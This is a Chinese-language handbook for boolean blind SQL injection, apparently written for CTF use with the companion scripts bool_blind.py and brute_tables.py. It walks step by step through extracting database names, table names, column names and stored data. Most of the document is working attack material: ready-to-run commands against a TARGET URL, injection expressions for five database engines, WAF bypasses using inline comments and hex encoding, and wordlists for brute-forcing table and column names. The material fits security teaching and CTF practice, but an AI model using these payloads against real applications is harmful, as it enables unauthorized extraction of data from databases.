# 表名不是 flag 怎么办 —— 布尔盲注下的表名/列名获取手册

> 配套脚本：`bool_blind.py`（同目录）
> 核心思路：**布尔盲注只是"每次问一个真假问题"，那么"列出所有表"就等价于"把字符串一位一位问出来"。**
> 表名、列名、库名、版本号，全都只是"另一个字符串"，把 `--expr` 换掉就行。

---

## 目录

- [0. 一句话结论](#0-一句话结论)
- [1. 第一步：确认注入真的通了](#1-第一步确认注入真的通了)
- [2. 第二步：用 information_schema 直接列出所有表](#2-第二步用-information_schema-直接列出所有表)
- [3. 第三步：列出目标表的所有列](#3-第三步列出目标表的所有列)
- [4. 第四步：取真实数据（表名列名都不同也能取）](#4-第四步取真实数据表名列名都不同也能取)
- [5. information_schema 走不通的 4 种绕过](#5-information_schema-走不通的-4-种绕过)
- [6. 常见表名/列名字典 + 批量爆破脚本](#6-常见表名列名字典--批量爆破脚本)
- [7. 数据库差异对照表](#7-数据库差异对照表)
- [8. 疑难杂症](#8-疑难杂症)
- [9. 快速命令卡片（可打印）](#9-快速命令卡片可打印)

---

## 0. 一句话结论

| 你想知道 | 把 `--expr` 换成 |
|---|---|
| 库名 | `ascii(substr(database(),{i},1))>{c}` |
| 所有表名 | `ascii(substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),{i},1))>{c}` |
| 某表的所有列名 | `ascii(substr((select group_concat(column_name) from information_schema.columns where table_name='flag'),{i},1))>{c}` |
| 数据 | `ascii(substr((select group_concat(列名) from 表名),{i},1))>{c}` |

**长度探测不用管**，脚本会自动把上面每一条里的 `substr(目标,...)` 抠出 `length(目标)` 来测长度。

---

## 1. 第一步：确认注入真的通了

抽一个你已知答案的字符串。版本号最好用，因为格式固定（如 `5.7.26`、`8.0.32`、`10.3.38-MariaDB`）：

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --expr "ascii(substr(version(),{i},1))>{c}" --len-expr "length(version())"
```

- 抽出 `5.7.26` 这类东西 → 注入通了，继续第 2 节。
- 输出是 `\x7f\x7f...` 或每次都不一样 → 回到 `README.md` 第 8 节排查（先跑 `--probe`）。

顺手也确认下当前库名：

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --expr "ascii(substr(database(),{i},1))>{c}" --len-expr "length(database())"
```

> 记住这个库名（比如 `ctf`、`security`），第 2 节过滤表名时用得上。

---

## 2. 第二步：用 information_schema 直接列出所有表

MySQL / MariaDB 5.0+ 都有 `information_schema`，一句话列出当前库所有表名（逗号分隔）：

### 方式 A：用脚本内置开关（最省事）

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --list-tables
```

等价于下面方式 B，只是 `--max-chars` 自动放大到 256。

### 方式 B：手写完整表达式（推荐，能自己改过滤条件）

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --max-chars 256 ^
  --expr "ascii(substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),{i},1))>{c}"
```

输出类似：

```
[+] 自动探测长度: 23   [length((select group_concat(table_name) from information_schema.tables where table_schema=database()))]
[+] 原始结果: 'flag,users,emails,secrets'
```

### 方式 C：先看一共有几张表（省时间）

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --expr "(select count(table_name) from information_schema.tables where table_schema=database())>0" ^
  --len-expr "length((select count(table_name) from information_schema.tables where table_schema=database())>0)"
```

上面这条只是确认"当前库里有表"。想知道**确切张数**，还是用字符串形式最省事（脚本会自动二分出数字）：

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --expr "ascii(substr((select count(table_name) from information_schema.tables where table_schema=database()),{i},1))>{c}"
```

返回 `4` 说明有 4 张表。表特别多时，先按"表名包含某关键字"缩小范围：

```bat
:: 只看名字里带 flag 的表（LIKE 过滤，省掉一大半请求）
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --max-chars 256 ^
  --expr "ascii(substr((select group_concat(table_name) from information_schema.tables where table_schema=database() and table_name like 0x25666c616725),{i},1))>{c}"
```

> `0x25666c616725` 就是 `%flag%` 的十六进制写法，用来绕过引号过滤。嫌麻烦可以直接写 `table_name like '%flag%'`（注意整个 `--expr` 用双引号包住，里面用单引号）。

### 方式 D：按顺序逐张取表名（表名超长、`group_concat` 被截断时用）

`group_concat` 默认最大 1024 字节，表多的时候会被截断。改成"取第 k 张表"：

```bat
:: 第 1 张表（MySQL：limit 0,1）
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --max-chars 64 ^
  --expr "ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),{i},1))>{c}"
:: 第 2 张表：把 0 改成 1，依此类推
```

先问总数（方式 C），再用 `limit 0,1 / 1,1 / 2,1 ...` 逐张抽，最稳。

---

## 3. 第三步：列出目标表的所有列

假设第 2 步发现表叫 `secrets`，那就查它的列：

```bat
:: 方式 A：内置开关
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --list-columns secrets

:: 方式 B：手写（可按库名一起过滤，避免同名列干扰）
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --max-chars 256 ^
  --expr "ascii(substr((select group_concat(column_name) from information_schema.columns where table_name='secrets' and table_schema=database()),{i},1))>{c}"
```

输出：

```
[+] 原始结果: 'id,secret_value,created_at'
```

**再判断哪一列最像 flag**：名字含 `flag` / `secret` / `value` / `content` / `flag_value` 的优先。

如果一张表的列很多，也可以用 `LIKE` 过滤：

```bat
--expr "ascii(substr((select group_concat(column_name) from information_schema.columns where table_name='secrets' and column_name like '%flag%'),{i},1))>{c}"
```

---

## 4. 第四步：取真实数据（表名列名都不同也能取）

拿到真实表名 `secrets` 和列名 `secret_value` 后：

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --table secrets --column secret_value
```

或者直接写表达式（更灵活）：

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --max-chars 128 ^
  --expr "ascii(substr((select group_concat(secret_value) from secrets),{i},1))>{c}"
```

### 4.1 只想取某一行（表里有多条记录）

```bat
:: MySQL：limit 0,1 取第一行
--expr "ascii(substr((select secret_value from secrets limit 0,1),{i},1))>{c}"
```

### 4.2 想一次取多列（用分隔符拼起来）

```bat
--expr "ascii(substr((select group_concat(concat_ws(0x7c,id,secret_value,created_at) separator 0x0a) from secrets),{i},1))>{c}"
```

- `0x7c` = `|`，`0x0a` = 换行。用十六进制可以绕开引号过滤。
- 输出会是一行行 `1|flag{...}|2024-01-01`，直接看就行。

### 4.3 一次性把所有库的表都拉出来（跨库）

```bat
--expr "ascii(substr((select group_concat(table_schema,0x2e,table_name) from information_schema.tables where table_schema not in (0x696e666f726d6174696f6e5f736368656d61,0x6d7973716c,0x706572666f726d616e63655f736368656d61,0x737973)),{i},1))>{c}"
```

`0x2e` 是 `.`，输出形如 `ctf.flag,ctf.users,test.secrets`。`0x69...` 那串是 `information_schema`、`mysql`、`performance_schema`、`sys` 四个系统库，过滤掉省请求。

### 4.4 表名/列名里有特殊字符

如果 `group_concat` 结果里混进了奇怪字符，加十六进制输出再本地解码：

```bat
--expr "ascii(substr((select hex(group_concat(table_name)) from information_schema.tables where table_schema=database()),{i},1))>{c}"
```

拿到的十六进制串丢进 [CyberChef](https://gchq.github.io/CyberChef/) 或：

```bat
python -c "print(bytes.fromhex('666c6167').decode())"
```

---

## 5. information_schema 走不通的 4 种绕过

题目可能：`information_schema` 关键字被 WAF 拦、数据库用户没权限、或者干脆不是 MySQL。

### 绕过 1：关键字被过滤 —— 大小写 / 注释 / 等价写法

```bat
:: 大小写混写 + 内联注释（MySQL 会把 /*! */ 里的内容当 SQL 执行）
--expr "ascii(substr((select group_concat(table_name) from /*!information_schema*/.tables where table_schema=database()),{i},1))>{c}"

:: 用 /*!50000information_schema*/ 指定版本
:: 用 %09（Tab）、%0a（换行）替代空格
```

`table_name` 被拦就换成 `column_name` 反查表：

```bat
--expr "ascii(substr((select group_concat(distinct table_name) from information_schema.columns where table_schema=database()),{i},1))>{c}"
```

`tables` 被拦就用 `columns`（反之亦然）—— 两者都能反推表名。

### 绕过 2：没有 information_schema 权限 —— 猜表名 + 存在性判断

布尔盲注最大的优势：**确认一个猜测只需 1~2 个请求**。

最标准的写法是直接问 `count(*) > 0`（纯数字比较，各数据库语义一致，不要写成 `ascii(count(*))>0`——MySQL 里 `ascii(0)` 是 NULL，容易踩坑）：

```bat
:: 存在叫 flag 的表吗？
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --expr "(select count(*) from information_schema.tables where table_schema=database() and table_name=0x666c6167)>0" ^
  --len-expr "length((select count(*) from information_schema.tables where table_schema=database() and table_name=0x666c6167)>0)"
```

不过**手动一个个猜太慢**，直接用配套的爆破脚本，字典里的名字会挨个自动判断（每个候选仅 2 个请求）：

```bat
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what table
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what column --table secrets
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what table --wordlist my.txt
```

连 `information_schema` 都不能用时，直接试着**从表里取数据**——语句报错等价于 FALSE，能取到就等于表存在：

```bat
:: 不用 information_schema 的存在性判断（--no-schema 模式）
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what table ^
  --no-schema --probe-column flag
```

或者干脆直接抽：

```bat
:: 直接从 flag 表取，能取到就是它
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --expr "ascii(substr((select group_concat(flag) from flag),{i},1))>{c}"
```

### 绕过 3：用 `mysql.user` / 其他内置表当跳板

如果 `information_schema` 被拦但有 `mysql` 库权限：

```bat
--expr "ascii(substr((select group_concat(table_name) from mysql.innodb_table_stats where database_name=database()),{i},1))>{c}"
```

MySQL 8.0 里 `mysql.innodb_table_stats` 常可用，能列出表名（没有列名，列名得靠猜）。

### 绕过 4：不是 MySQL

| 数据库 | 列所有表 |
|---|---|
| PostgreSQL | `ascii(substr((select string_agg(tablename,',') from pg_tables where schemaname='public'),{i},1))>{c}` |
| SQL Server | `ascii(substr((select stuff((select ','+name from sys.tables for xml path('')),1,1,'')),{i},1))>{c}` |
| Oracle | `ascii(substr((select listagg(table_name,',') within group (order by table_name) from user_tables),{i},1))>{c}` |
| SQLite | `ascii(substr((select group_concat(name) from sqlite_master where type='table'),{i},1))>{c}` |

PostgreSQL 的长度表达式要用 `length(...)`（脚本会自动推导，能直接用）。

---

## 6. 常见表名/列名字典 + 批量爆破脚本

### 6.1 表名字典（按 CTF 出现频率排序）

```
flag  flags  Flag  FLAG  secret  secrets  secret_flag  key  keys  key_flag
ctf  ctf_flag  web_flag  flag_table  flagtable  flags_table  the_flag
answer  answers  result  results  data  datas  info  information  detail
admin  admins  user  users  member  members  account  accounts
message  messages  news  article  articles  post  posts  comment  comments
email  emails  mail  mails  note  notes  diary  log  logs
backup  backups  bak  tmp  temp  test  tests  db  database  sqli  inject
f1ag  fl4g  fllag  flaag  flag1  flag2  flag_1  secret1  hidden  treasure
```

### 6.2 列名字典

```
flag  flags  Flag  FLAG  f1ag  fl4g  secret  secrets  secret_value  secretvalue
value  values  val  content  contents  data  info  detail  answer  key  keys
name  title  text  msg  message  body  description  remark  note  pass  password
username  user  id  uid  email  mail  addr  created_at
```

### 6.3 批量爆破脚本（表名 / 列名）

同目录已经带了一个可直接用的 **`brute_tables.py`**：内置 76 个常见表名、42 个常见列名，用 `count(*)>0` 做存在性判断，**每个候选只花 2 个请求**。

```bat
:: 爆破表名（内置字典）
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what table

:: 爆破列名（要先知道表名）
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what column --table secrets

:: 自定义字典（每行一个名字，# 开头是注释）
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what table --wordlist my.txt

:: 不用 information_schema，直接猜"能不能从这个表读到数据"
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what table ^
  --no-schema --probe-column flag

:: 被限流时
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what table ^
  --delay 0.15 --threads 1
```

输出示例：

```
[+] 自检通过
[*] 候选 76 个，每个约 2 个请求（命中即停）
  [+] 命中: flag
  [+] 命中: users
============================================================
[+] table 共命中 2 个: flag, users
[*] 请求 158 | 错误 0
============================================================
```

`brute_tables.py` 复用了 `bool_blind.py` 的请求引擎和判定器，所以 `--preset / --inject / --proxy / -H / -b / --match / --delay` 这些参数含义完全一样。退出码：`0` 有命中、`2` 没命中、`1` 出错。

### 6.4 更省事的办法：让脚本一次问完

字典里几十个名字，其实可以用 **`LIKE` + `group_concat` 一次筛出来**：

```bat
:: 一次性列出所有"名字里含 flag/secret/key"的表
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --max-chars 256 ^
  --expr "ascii(substr((select group_concat(table_name) from information_schema.tables where table_schema=database() and (table_name like '%flag%' or table_name like '%secret%' or table_name like '%key%')),{i},1))>{c}"
```

比逐个爆破快一个数量级，先试这个，不行再回到字典。

---

## 7. 数据库差异对照表

| 目的 | MySQL | PostgreSQL | SQL Server | Oracle | SQLite |
|---|---|---|---|---|---|
| 当前库 | `database()` | `current_database()` | `db_name()` | `ora_database_name` | 无（`main`） |
| 长度函数 | `length()` | `length()` | `len()` | `length()` | `length()` |
| 取子串 | `substr(s,i,1)` | `substr(s,i,1)` | `substring(s,i,1)` | `substr(s,i,1)` | `substr(s,i,1)` |
| 转 ASCII | `ascii(s)` | `ascii(s)` | `ascii(s)` | `ascii(s)` | 无（用 `unicode(s)`） |
| 多行拼接 | `group_concat(x)` | `string_agg(x,',')` | `for xml path('')` | `listagg(x,',')` | `group_concat(x)` |
| 列表名 | `information_schema.tables` | `pg_tables` / `information_schema.tables` | `sys.tables` | `user_tables` | `sqlite_master` |
| 列名 | `column_name` | `column_name` | `name` | `column_name` | `sql` 里靠猜 |

脚本对 `substr(...)` 的目标做括号配对，所以 `substring(...)` / `mid(...)` 这类写法也能推导出 `length()`；实在推导不出来就加 `--len-expr`。

SQL Server 示例（`len()` + `substring()`）：

```bat
python bool_blind.py --url "http://TARGET/x.aspx?id=*" --preset int ^
  --expr "ascii(substring((select name from sys.tables order by name offset 0 rows fetch next 1 rows only),{i},1))>{c}" ^
  --len-expr "len((select name from sys.tables order by name offset 0 rows fetch next 1 rows only))"
```

---

## 8. 疑难杂症

| 现象 | 原因 | 解决 |
|---|---|---|
| 只能取到 `information_schema` 里的部分内容 | 数据库用户权限不足 | 换 `mysql.innodb_table_stats`，或直接猜表名 |
| 表名列表被截断，最后几个表看不全 | `group_concat` 默认上限 1024 字节 | 用 `limit k,1` 逐张取；或 `set session group_concat_max_len=99999`（需堆叠注入） |
| 取出来一堆重复表名 | 多库同名 | `where table_schema=database()` 限定当前库 |
| 表名有十几个，一个个抽太慢 | 没必要全抽 | 先用 `like '%flag%'` 过滤（见 6.4） |
| `--list-tables` 一开始就报长度为 0 | 表名列表为空 / 当前库没表 | 去掉 `table_schema=database()` 试试全部库 |
| 数字型题目 `--preset int` 结果全错 | URL 写成了 `id=1*` | 改成 `id=*`（见 `README.md` 第 4 节） |
| 抽出来的东西像是 base64 | 数据本身被编码存储 | 加一层 `to_base64`/`hex`，本地解码 |
| 不知道 flag 在第几行 | 表里多行 | 用 `limit k,1` 从第 0 行开始逐行取 |

---

## 9. 快速命令卡片（可打印）

```bat
:: ---------- 0. 连通性 ----------
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --probe
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --expr "ascii(substr(version(),{i},1))>{c}" --len-expr "length(version())"

:: ---------- 1. 库名 ----------
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --expr "ascii(substr(database(),{i},1))>{c}" --len-expr "length(database())"

:: ---------- 2. 所有表名 ----------
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --list-tables
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --max-chars 256 --expr "ascii(substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),{i},1))>{c}"

:: ---------- 3. 表张数 / 存在性 ----------
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --expr "ascii(substr((select count(table_name) from information_schema.tables where table_schema=database()),{i},1))>{c}"

:: ---------- 3b. 字典爆破表名 / 列名（推荐，每个候选仅 2 个请求） ----------
python brute_tables.py --url "http://T/x.php?id=*" --preset gt-id --what table
python brute_tables.py --url "http://T/x.php?id=*" --preset gt-id --what column --table 表名
python brute_tables.py --url "http://T/x.php?id=*" --preset gt-id --what table --wordlist my.txt
python brute_tables.py --url "http://T/x.php?id=*" --preset gt-id --what table --no-schema

:: ---------- 4. 某表的列名 ----------
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --list-columns 表名
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --max-chars 256 --expr "ascii(substr((select group_concat(column_name) from information_schema.columns where table_name='表名' and table_schema=database()),{i},1))>{c}"

:: ---------- 5. 取数据 ----------
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --table 表名 --column 列名
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --max-chars 128 --expr "ascii(substr((select group_concat(列名) from 表名),{i},1))>{c}"
python bool_blind.py --url "http://T/x.php?id=*" --preset gt-id --max-chars 128 --expr "ascii(substr((select 列名 from 表名 limit 0,1),{i},1))>{c}"

:: ---------- 6. 关键字被拦时 ----------
:: 引号 → 十六进制：  'flag' 写成 0x666c6167
:: information_schema → /*!information_schema*/
:: tables ↔ columns 互换反查
```

**推荐流程**：`version()` → `database()` → 表名 → 列名 → 数据。每一步都先跑 `--probe` 确认判定没坏，再往下走。
